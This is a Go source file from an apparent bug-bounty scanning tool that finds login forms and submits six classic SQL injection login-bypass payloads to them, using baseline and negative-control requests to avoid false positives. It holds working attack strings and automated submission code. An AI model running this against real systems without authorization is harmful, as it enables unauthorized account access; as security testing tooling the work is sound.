// Package sqliauthbypass tries classic, well-documented SQL injection
// login-bypass payloads (HackTricks' "Login bypass List" -- the
// generic "') OR ('1'='1"/comment-terminated-username family, not a
// DBMS-specific gadget) against a detected login form. Unlike
// blindsqli (which needs a response that visibly differs between a
// TRUE and FALSE condition to prove a parameter is injectable at all)
// this only needs one signal: did the login itself succeed with no
// valid credentials -- the same login-form-disappeared oracle
// authcrawl's own real login and nosqli's own NoSQL-operator bypass
// already use, so this package mirrors nosqli's exact structure and
// only differs in the payload catalog (SQL comment/quote-closing
// syntax injected into a field's VALUE, not bracket-notation operators
// injected into a field's NAME).
package sqliauthbypass

import (
	"context"
	"crypto/tls"
	"io"
	"net/http"
	"net/http/cookiejar"
	"net/url"
	"strconv"
	"strings"
	"time"

	"bbtool/internal/htmlform"
	"bbtool/internal/httpcheck"
	"bbtool/internal/httpproxy"
	"bbtool/internal/ratelimit"
	"bbtool/internal/rawreq"
)

const (
	SeverityInfo = "info"
	SeverityHigh = "high"
)

// Finding is one observation or confirmed result from this package.
type Finding struct {
	Title       string
	Severity    string
	Description string
	Evidence    string
	URL         string
	Exploited   bool
	RawRequest  string
}

// LoginForm is a detected login form worth testing.
type LoginForm struct {
	PageURL, ActionURL, Method, UsernameField, PasswordField string
	Hidden                                                   map[string]string
}

// usernameFieldNeedles are substrings looked for (case-insensitively)
// in an input's name to recognize it as the username/email field
// alongside a password field -- identical to nosqli's own list, since
// this is the same generic "find a login form" problem.
var usernameFieldNeedles = []string{"email", "username", "user", "login", "uid"}

// DetectLoginForm finds the first form on the page with both a
// password input and a plausible username/email input.
func DetectLoginForm(pageURL, body string) (LoginForm, bool) {
	for _, form := range htmlform.Parse(body) {
		pwFields := form.InputsOfType("password")
		if len(pwFields) == 0 {
			continue
		}
		var userField string
		for _, in := range form.Inputs {
			lname := strings.ToLower(in.Name)
			for _, needle := range usernameFieldNeedles {
				if strings.Contains(lname, needle) {
					userField = in.Name
					break
				}
			}
			if userField != "" {
				break
			}
		}
		if userField == "" {
			continue
		}
		actionURL, err := form.ResolveAction(pageURL)
		if err != nil {
			continue
		}
		method := strings.ToUpper(strings.TrimSpace(form.Method))
		if method == "" {
			method = http.MethodPost
		}
		hidden := map[string]string{}
		for _, in := range form.InputsOfType("hidden") {
			hidden[in.Name] = in.Value
		}
		// See htmlform.Form.SubmitFieldValue's own doc comment: a login
		// form gated behind a named submit button (`isset($_POST['Login']))`,
		// an extremely common real-world pattern) never runs its handler
		// at all without this -- every auth-bypass attempt below would
		// otherwise reach the action URL but silently no-op, indistinguishable
		// from a genuinely failed bypass.
		if name, value, ok := form.SubmitFieldValue(); ok {
			hidden[name] = value
		}
		return LoginForm{PageURL: pageURL, ActionURL: actionURL, Method: method, UsernameField: userField, PasswordField: pwFields[0].Name, Hidden: hidden}, true
	}
	return LoginForm{}, false
}

func newClient(ctx context.Context) *http.Client {
	transport := &http.Transport{TLSClientConfig: &tls.Config{InsecureSkipVerify: true}}
	httpproxy.Apply(ctx, transport)
	// Jar is required, not optional: the whole point of this package is
	// submitting the login form and checking whether the result LOOKS
	// authenticated. A real successful login commonly responds with
	// Set-Cookie (the new session) on the very redirect this client
	// already follows -- without a Jar, Go's net/http silently drops
	// that Set-Cookie and never sends it back on the auto-followed
	// request, so a genuinely successful bypass lands on the
	// now-anonymous next page, which (if IT also gates on
	// authentication) still shows a login form -- looksLikeLoginFormStillPresent
	// then wrongly reports "the bypass didn't work" for an injection
	// that actually succeeded server-side. Found live (2026-09-22,
	// dssectrainer.24livehost.com): no Jar meant a real login-bypass
	// SQLi on login.php could never be confirmed this way.
	jar, _ := cookiejar.New(nil)
	return &http.Client{
		Timeout:   15 * time.Second,
		Transport: ratelimit.WrapTransport(ctx, transport),
		Jar:       jar,
		CheckRedirect: func(req *http.Request, via []*http.Request) error {
			if len(via) >= 5 {
				return http.ErrUseLastResponse
			}
			return nil
		},
	}
}

type submitResult struct {
	status     int
	body       string
	rawRequest string
}

func submitLogin(ctx context.Context, client *http.Client, form LoginForm, fields map[string]string) (submitResult, error) {
	data := url.Values{}
	for k, v := range form.Hidden {
		data.Set(k, v)
	}
	for k, v := range fields {
		data.Set(k, v)
	}
	req, err := http.NewRequestWithContext(ctx, form.Method, form.ActionURL, strings.NewReader(data.Encode()))
	if err != nil {
		return submitResult{}, err
	}
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	resp, err := client.Do(req)
	if err != nil {
		return submitResult{}, err
	}
	defer resp.Body.Close()
	body, _ := io.ReadAll(io.LimitReader(resp.Body, 64*1024))
	return submitResult{status: resp.StatusCode, body: string(body), rawRequest: rawreq.Capture(req)}, nil
}

func looksLikeLoginFormStillPresent(body string) bool {
	for _, f := range htmlform.Parse(body) {
		if f.HasInputType("password") {
			return true
		}
	}
	return false
}

// sqliAuthBypassPayloads are HackTricks' own "Login bypass List"
// generic payloads -- deliberately small and curated (not the full
// wordlist, which is a login-attempt burst better suited for a
// dedicated wordlist-driven tool): one of each real-world quote/
// comment-closing style (single-quote, double-quote, parenthesis-
// closed) crossed with the two comment syntaxes MySQL/SQLite/
// PostgreSQL/MSSQL all understand in some form (--  needs a trailing
// space per MySQL's own comment syntax; # is MySQL-only but harmless
// elsewhere), plus the classic "comment out the rest of the query"
// username-only variant. Injected into the field VALUE (unlike
// nosqli's field-NAME bracket-notation injection) since this is
// exploiting the SQL query string itself, not a parameter-parsing
// quirk.
var sqliAuthBypassPayloads = []struct{ label, username string }{
	{"OR 1=1 (single-quote, -- comment)", "admin' OR '1'='1'-- -"},
	{"OR 1=1 (single-quote, # comment)", "admin' OR '1'='1'#"},
	{"OR 1=1 (double-quote, -- comment)", `admin" OR "1"="1"-- -`},
	{"OR 1=1 (parenthesis-closed, -- comment)", "admin') OR ('1'='1'-- -"},
	{"comment-terminated username only (-- comment)", "admin'-- -"},
	{"comment-terminated username only (# comment)", "admin'#"},
}

// TestLoginBypass tries each classic SQLi auth-bypass payload against
// form and reports a Finding only when the login form disappears for
// the injected attempt but not for a same-request wrong-credentials
// baseline (the exact same oracle nosqli's own bracket-notation bypass
// check already uses) NOR for a negative-control payload (see
// controlPayload) that also carries SQL metacharacters without being a
// valid bypass; a payload that's cleanly rejected produces no Finding
// at all (see onAttempt for live-log visibility into what was tried).
//
// The negative control matters because the payloads below are exactly
// the shape (a lone `'`, `"`, or `)` plus a comment marker) a WAF is
// commonly tuned to block outright with a generic interstitial page, or
// that can break a naively-built query into a raw 500 error -- both of
// which also make the login form "disappear" with zero real bypass
// having occurred. If a payload with a stray quote but no valid
// bypass shape ALSO makes the form vanish, that's WAF/error noise, not
// evidence of injection, and every real payload against this same form
// gets downgraded accordingly.
const controlPayload = "admin' bbtool-not-a-real-bypass"

func TestLoginBypass(ctx context.Context, form LoginForm, onAttempt func(string)) []Finding {
	client := newClient(ctx)
	baseline, err := submitLogin(ctx, client, form, map[string]string{
		form.UsernameField: "bbtool-nonexistent-user",
		form.PasswordField: "bbtool-wrong-password",
	})
	if err != nil {
		return []Finding{{
			Title:       "Could not test SQL injection login bypass",
			Severity:    SeverityInfo,
			Description: "Submitting a wrong-credentials baseline to " + form.ActionURL + " failed: " + err.Error(),
			URL:         form.ActionURL,
		}}
	}
	baselineHasForm := looksLikeLoginFormStillPresent(baseline.body)

	// controlHasForm defaults to true (i.e. "control looks like a normal
	// rejection") when the control request itself fails to send -- if we
	// can't tell either way, don't let that suppress every real finding.
	controlHasForm := true
	if control, err := submitLogin(ctx, client, form, map[string]string{
		form.UsernameField: controlPayload,
		form.PasswordField: "bbtool-any-password",
	}); err == nil {
		controlHasForm = looksLikeLoginFormStillPresent(control.body)
	}

	var out []Finding
	for _, p := range sqliAuthBypassPayloads {
		if ctx.Err() != nil {
			break
		}
		if onAttempt != nil {
			onAttempt("trying SQL injection login bypass (" + p.label + ") against " + form.ActionURL)
		}
		fields := map[string]string{
			form.UsernameField: p.username,
			form.PasswordField: "bbtool-any-password",
		}
		res, err := submitLogin(ctx, client, form, fields)
		if err != nil {
			continue
		}
		resHasForm := looksLikeLoginFormStillPresent(res.body)

		if baselineHasForm && !resHasForm {
			// Re-verify the control FRESH, right now -- not the stale
			// pre-loop snapshot. bbtool itself sends a wrong-credentials
			// baseline, a control, and up to len(sqliAuthBypassPayloads)
			// more failed logins against this SAME account in rapid
			// sequence; a real account-lockout/rate-limit policy can
			// trigger partway through this loop, making the form vanish
			// for EVERY remaining payload with no real bypass at all.
			// The stale controlHasForm captured before the loop started
			// would still read true at that point and misreport every
			// one of them as a confirmed bypass -- a real false positive
			// found live (client-reported "exploitable" findings that
			// don't reproduce). If lockout has now kicked in, stop
			// testing this form entirely: every remaining payload would
			// show the identical false signal.
			freshControlHasForm := controlHasForm
			if control, cerr := submitLogin(ctx, client, form, map[string]string{
				form.UsernameField: controlPayload,
				form.PasswordField: "bbtool-any-password",
			}); cerr == nil {
				freshControlHasForm = looksLikeLoginFormStillPresent(control.body)
			}
			if !freshControlHasForm {
				out = append(out, Finding{
					Title:    "Stopped testing SQL injection login bypass -- form appears locked out or is blocking any quote character",
					Severity: SeverityInfo,
					Description: "After submitting username " + strconv.Quote(p.username) + " to " + form.ActionURL + ", a freshly re-checked negative-control " +
						"payload with no valid bypass shape ALSO made the login form disappear -- either an account-lockout/rate-limiting control triggered " +
						"by bbtool's own repeated failed-login attempts, or a WAF/error page blocking any stray quote character; either way, not a real " +
						"bypass. Testing further payloads against this same account would produce the same false signal, so this form was not tested further.",
					Evidence: "username=" + p.username,
					URL:      form.ActionURL, RawRequest: res.rawRequest,
				})
				break
			}
			// The control (a bare stray quote + benign text, no OR/UNION/
			// comment syntax -- deliberately NOT attack-shaped) only ever
			// catches a GENERIC "blocks any quote" WAF rule, same as the
			// freshControlHasForm check just above. A WAF signature keyed
			// on the actual ATTACK shape (' OR '1'='1, UNION SELECT, a
			// comment terminator) never fires on that bare control at
			// all, so it stays silent while blocking only THIS specific
			// payload -- passing every check above and otherwise
			// reporting a false "not a WAF block" bypass, the exact
			// opposite of what this payload's own response actually
			// shows. Checked directly, only here (not earlier, which
			// would also swallow the generic-WAF diagnostic finding
			// above), since the control can never surface this specific
			// confound on its own. Found in the 2026-10-19 codebase
			// audit, same evening and bug class as blindsqli/nosqli's
			// live Cloudflare false positive.
			if httpcheck.LooksLikeBlockPage(res.body) || httpcheck.LooksLikeClientRedirect(res.body) {
				continue
			}
			out = append(out, Finding{
				Title:     "SQL injection login bypass (" + p.label + ")",
				Severity:  SeverityHigh,
				Exploited: true,
				Description: "Submitting username " + strconv.Quote(p.username) + " (a classic SQL injection auth-bypass payload) to " + form.ActionURL +
					" made the login form disappear (status " + strconv.Itoa(res.status) + "), while a same-request wrong-credentials baseline (status " +
					strconv.Itoa(baseline.status) + ") still showed it, and a negative-control payload with SQL metacharacters but no valid bypass shape " +
					"(" + strconv.Quote(controlPayload) + "), re-checked fresh immediately after this same payload, still showed it too -- this looks " +
					"like the login was bypassed without valid credentials, not a WAF block, query error, or lockout triggered by any stray quote " +
					"character or by bbtool's own repeated attempts.",
				Evidence: "username=" + p.username,
				URL:      form.ActionURL, RawRequest: res.rawRequest,
			})
		}
		// No Finding when the payload was rejected, deliberately: up to 6
		// curated payloads x every login form on the site would otherwise
		// persist an Info "tried, not exploitable" row for EVERY clean
		// rejection -- the same "attempted, not confirmed" noise class the
		// 403/401-bypass listing rule (and this loop's own onAttempt
		// callback, which already carries every attempt to the live log)
		// exist to avoid elsewhere. See racecheck.go's identical fix for
		// the same reasoning.
	}
	return out
}
